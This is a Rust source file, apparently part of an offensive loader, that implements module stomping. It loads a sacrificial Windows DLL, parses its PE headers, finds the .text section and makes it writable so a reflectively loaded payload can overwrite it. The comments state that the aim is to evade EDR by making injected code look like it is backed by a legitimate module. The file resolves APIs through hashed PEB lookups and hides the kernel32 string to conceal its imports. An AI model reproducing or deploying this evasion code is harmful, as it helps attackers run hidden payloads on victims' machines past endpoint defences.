//! Module Stomping — loads a sacrificial DLL via LoadLibrary and returns
//! its .text section for overwriting with the reflective-loaded payload.
//!
//! By using LoadLibrary, the sacrificial DLL is properly registered in the
//! PEB's InLoadOrderModuleList. This means:
//!   - Thread start addresses that point into this memory appear legitimate
//!   - Stack walks see a PEB-registered module (not unbacked memory)
//!   - VirtualQuery reports MEM_IMAGE (not MEM_PRIVATE)
//!
//! The sacrificial DLL should be:
//!   - Large enough to hold the payload's .text section
//!   - Not critical to the process (e.g. not ntdll, kernel32)
//!   - Rarely monitored by EDR (avoid commonly abused DLLs)

use std::ffi::c_void;

/// Information about the stomped module's memory region
pub struct StompedModule {
    /// Base address of the loaded sacrificial DLL
    pub image_base: *mut u8,
    /// Start of the .text (code) section
    pub text_section: *mut u8,
    /// Size of the .text section
    pub text_size: usize,
    /// Total size of the loaded image
    pub total_size: usize,
}

/// List of sacrificial DLLs to try, ordered by preference.
/// Requirements: large .text section, not critical, rarely monitored.
const SACRIFICIAL_DLLS: &[&[u8]] = &[
    b"xpsservices.dll\0",
    b"propsys.dll\0",
    b"dbghelp.dll\0",
    b"mskeyprotect.dll\0",
    b"cryptsp.dll\0",
];

/// Load a sacrificial DLL via LoadLibrary and locate its .text section.
///
/// # Arguments
/// * `min_size` — Minimum size needed for the payload. If no sacrificial DLL
///   has a large enough .text section, returns an error.
///
/// # Safety
/// This function calls LoadLibraryA and reads PE headers from loaded modules.
pub unsafe fn prepare_stomped_memory(min_size: usize) -> Result<StompedModule, &'static str> {
    // Resolve LoadLibraryA via PEB
    let load_library_a = unsafe { crate::get_load_library_a() };

    for dll_name in SACRIFICIAL_DLLS {
        let h_module = unsafe { load_library_a(dll_name.as_ptr()) };
        if h_module.is_null() {
            continue;
        }

        let base = h_module as *mut u8;

        // Parse PE headers of the loaded DLL
        let dos_magic = unsafe { *(base as *const u16) };
        if dos_magic != 0x5A4D {
            continue;
        }

        let e_lfanew = unsafe { *(base.add(0x3C) as *const u32) } as usize;
        let nt = unsafe { base.add(e_lfanew) };
        let nt_sig = unsafe { *(nt as *const u32) };
        if nt_sig != 0x00004550 {
            continue;
        }

        let file_header = unsafe { nt.add(4) };
        let number_of_sections = unsafe { *(file_header as *const u16) } as usize;
        let size_of_optional = unsafe { *(file_header.add(16) as *const u16) } as usize;
        let size_of_image = unsafe { *(nt.add(24 + 56) as *const u32) } as usize;

        // Walk sections to find .text
        let first_section = unsafe { file_header.add(20 + size_of_optional) };
        for i in 0..number_of_sections {
            let section = unsafe { first_section.add(i * 40) };

            // Read section name (8 bytes)
            let mut name_buf = [0u8; 8];
            unsafe {
                std::ptr::copy_nonoverlapping(section, name_buf.as_mut_ptr(), 8);
            }

            // Check for ".text" section
            let is_text = name_buf.starts_with(b".text");

            // Also check for executable sections if .text isn't found by name
            let characteristics = unsafe { *(section.add(36) as *const u32) };
            let is_executable = characteristics & 0x20000000 != 0; // IMAGE_SCN_MEM_EXECUTE

            if is_text || (i == 0 && is_executable) {
                let virtual_address = unsafe { *(section.add(12) as *const u32) } as usize;
                let virtual_size = unsafe { *(section.add(8) as *const u32) } as usize;

                if virtual_size >= min_size {
                    // Make the section writable so we can stomp it
                    let kernel32_wide: [u16; 13] = [
                        'k' as u16, 'e' as u16, 'r' as u16, 'n' as u16, 'e' as u16, 'l' as u16,
                        '3' as u16, '2' as u16, '.' as u16, 'd' as u16, 'l' as u16, 'l' as u16, 0
                    ];
                    let k32_hash = crate::peb::djb2_hash_wide_case_insensitive(&kernel32_wide);
                    let k32 = unsafe { crate::peb::get_module_handle(k32_hash) };
                    let vp_ptr = unsafe { crate::peb::get_proc_address(k32, crate::peb::djb2_hash(b"VirtualProtect")) };

                    if !vp_ptr.is_null() {
                        type FnVP = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
                        let virtual_protect: FnVP = unsafe { std::mem::transmute(vp_ptr) };
                        let mut old_protect: u32 = 0;
                        let text_addr = unsafe { base.add(virtual_address) };
                        unsafe {
                            virtual_protect(text_addr as *mut c_void, virtual_size, 0x04 /* PAGE_READWRITE */, &mut old_protect);
                        }
                    }

                    debug_print!("Stomped module: .text at {:p}, size: 0x{:X}", unsafe { base.add(virtual_address) }, virtual_size);

                    return Ok(StompedModule {
                        image_base: base,
                        text_section: unsafe { base.add(virtual_address) },
                        text_size: virtual_size,
                        total_size: size_of_image,
                    });
                }
            }
        }
    }

    Err("No suitable sacrificial DLL found with large enough .text section")
}
